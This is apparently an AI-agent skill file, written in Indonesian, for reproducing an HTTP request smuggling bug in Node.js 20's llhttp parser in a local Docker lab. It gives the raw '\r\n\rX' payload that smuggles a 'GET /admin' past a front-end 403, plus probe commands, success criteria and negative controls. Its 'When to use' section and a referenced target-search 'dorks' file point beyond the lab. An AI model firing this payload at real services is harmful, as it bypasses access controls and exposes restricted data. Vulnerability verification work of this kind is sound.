---
name: hx-poc-http-smuggling-node-cr
description: 'Use when node 20 desync menerima terminasi header \r\n\rX.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: [http-smuggling, llhttp, node, desync, cve-2025-23167, docker]
triggers: [node 20 di belakang proxy, dua status line satu koneksi, ACL front 403, cek versi llhttp]
dependencies: [docker, python3, curl, node]
metadata:
  hermes:
    category: security
    tags: [http-smuggling, llhttp, node, desync, cve-2025-23167, docker]
    related_skills: [hx-poc-crlf-header-injection, hx-ffuf-kalibrasi]
---

# Request smuggling via terminasi header `\r\n\rX` (llhttp v8)

Node.js 20.x memakai llhttp v8 yang menerima `\r\n\r` sebagai akhir blok header — padahal standar
menuntut `\r\n\r\n`. Byte `X` sesudahnya dibuang parser, sisa buffer dianggap **request kedua**.
Satu kiriman klien menghasilkan dua respons dari backend: request selundupan dieksekusi tanpa pernah
dilihat front-end, jadi ACL front (403 `/admin`, pembatasan path, rate limit) terlewati.

Lingkungan: Docker lokal, `node:20.11-alpine` (llhttp 8.1.1) + front `python:3-alpine`. Tanpa dana,
tanpa kunci API. Kelas CWE-444, CVE-2025-23167 (HIGH).

## When to use

- Target memantulkan `X-Powered-By: Express` / `Server` yang menandakan Node 20.x di belakang proxy.
- Ada front-end yang memblokir path ( `/admin`, `/internal`, `/metrics` ) tapi backend tetap Node 20.
- Perlu membuktikan duplikasi respons dari satu request, bukan sekadar 404/403.

Bukan untuk: pipelining normal (`\r\n\r\n` ganda, front yang mem-parse ulang tetap memblokir), atau
CRLF injection ke header respons (pakai `hx-poc-crlf-header-injection`).

## Prasyarat

- Docker; image `node:20.11-alpine` (rentan) dan `node:22-alpine` (kontrol negatif, llhttp 9.5.0).
- Lab `smuggle23167` (lihat `references/lab-smuggle-23167.md`), port `:8886` backend rentan,
  `:8887` backend fixed, `:8895`/`:8896` front.
- `python3` untuk probe socket mentah; `curl` hanya untuk baseline (curl mem-parse, tidak melihat desync).
- Front wajib **byte-forwarding** (tanpa parse ulang). `nginx`/`haproxy`/`caddy` menolak `\rX` dengan 400
  — lihat Jebakan.

## Prosedur

1. Rekam baseline: path terlarang harus 403 di front, path publik 200, versi backend terlihat.
```bash
curl -s -o /dev/null -w 'admin=%{http_code}\n' http://127.0.0.1:8895/admin
curl -s http://127.0.0.1:8895/ ; docker exec s23167-vuln node -p "process.version+' '+process.versions.llhttp"
```
2. Susun satu kiriman: request publik yang header terakhirnya ditutup `\r\n\r` + `X`, lalu request
   selundupan menempel tanpa baris kosong di antaranya:
```
GET / HTTP/1.1
Host: 127.0.0.1
Connection: keep-alive
\rXGET /admin HTTP/1.1
Host: 127.0.0.1
Connection: close

```
3. Kirim mentah lewat socket dan hitung status line — dua `HTTP/1.1` berarti desync terjadi:
```bash
python3 probe.py 127.0.0.1 8895
```
4. Pastikan rahasia benar-benar keluar, bukan sekadar dua respons: cari `FLAG{` di byte balasan.
   `probe.py` mencetak `status lines: 2 | FLAG present: True`.
5. Ulangi 3x untuk kestabilan; hitungan status line harus tetap 2 dan `FLAG` tetap ada.
6. Jalankan kontrol negatif: payload byte-identik ke front yang backend-nya `node:22` — harus 400 dan
   satu status line, tanpa `FLAG`.
```bash
python3 probe.py 127.0.0.1 8896
```
7. Simpan balasan mentah (`evidence/pos-b.txt`, `evidence/neg-1.txt`) lalu matikan lab.

## Kriteria bukti

- Satu kiriman → **dua** status line di koneksi yang sama (`count(b'HTTP/1.1 ') == 2`).
- Respons kedua berasal dari path terlarang dan memuat rahasia backend (`FLAG{...}`), sementara `curl`
  langsung ke path itu tetap 403.
- Kontrol negatif byte-identik pada backend fixed: 400, satu status line, tanpa rahasia.
- Versi tercatat: rentan `v20.11.1 llhttp 8.1.1`; fixed `v22.24.0 llhttp 9.5.0`.

## Jebakan

- `curl` tidak cukup: curl mem-parse sendiri dan menutup koneksi setelah respons pertama — pakai socket.
- Keluarga bug ini bergeser antar-versi: CVE-2023-30589 (CR tanpa LF memisah header) dan llhttp issue #877 (bare LF di request line) — catat `process.versions.llhttp`, bukan cuma versi node.
- `nginx`, `haproxy`, dan `caddy` **menolak** `\rX` dengan 400 (pengurai ketat). Desync hanya muncul bila
  hop depan meneruskan byte apa adanya (TCP LB, WAF, proxy tanpa pipelining). Jangan simpulkan "tidak
  rentan" hanya karena front ketat menolak — uji backend langsung di `:8886`.
- Front yang mem-parse ulang sisa buffer juga akan memblokir request kedua: kembalikan front ke mode
  forward-only sebelum uji.
- Aman sampai llhttp v9: node 20.19.2+ dan seluruh node 22. Cek `process.versions.llhttp`, bukan hanya
  nomor versi node.
- `Connection: close` wajib di request selundupan, kalau tidak probe menggantung sampai keep-alive timeout
  dan hitungan status line jadi tidak deterministik.
- Payload `\r\n\r\n` ganda adalah pipelining biasa; jangan dipakai sebagai bukti desync.

## Verifikasi

- Ulangi 3x: `status lines: 2 | FLAG present: True` konsisten.
- Kontrol negatif wajib: payload sama ke `:8896` (backend fixed) → `HTTP/1.1 400`, `status lines: 1`.
- Kontrol ACL: `GET /admin` langsung ke front harus 403, bukan 200.
- Cek versi kedua kontainer sebelum menyimpulkan (`llhttp 8.1.1` vs `9.5.0`).
- Tempel 3 baris keluaran asli (status line, body ber-FLAG, 400 kontrol) di `verification.md`.

## Rujukan

- `references/lab-smuggle-23167.md` — Dockerfile, front.py, probe.py, pembersihan.
- `references/dorks.md` — pencarian target Node 20 di belakang proxy (≤25 baris).
- `verification.md` — keluaran mentah percobaan.
- `provenance.md` — sumber CVE-2025-23167 + sha repo PoC dan lisensi.

## Sumber diperiksa

- `https://nvd.nist.gov/vuln/detail/CVE-2023-30589` — parser llhttp tidak ketat soal CRLF: CR tanpa LF sudah cukup memisah header-field, padahal RFC 7230 menuntut CRLF; v16/v18/v20 terdampak (dibuka 2026-12-21).
- `https://github.com/nodejs/llhttp/issues/877` — `llhttp_set_lenient_optional_cr_before_lf` mendokumentasikan LF tanpa CR sebagai pemicu smuggling; `url.ts` menerima bare LF di request line di mode strict (dilaporkan 2026-08-23) (dibuka 2026-12-21).
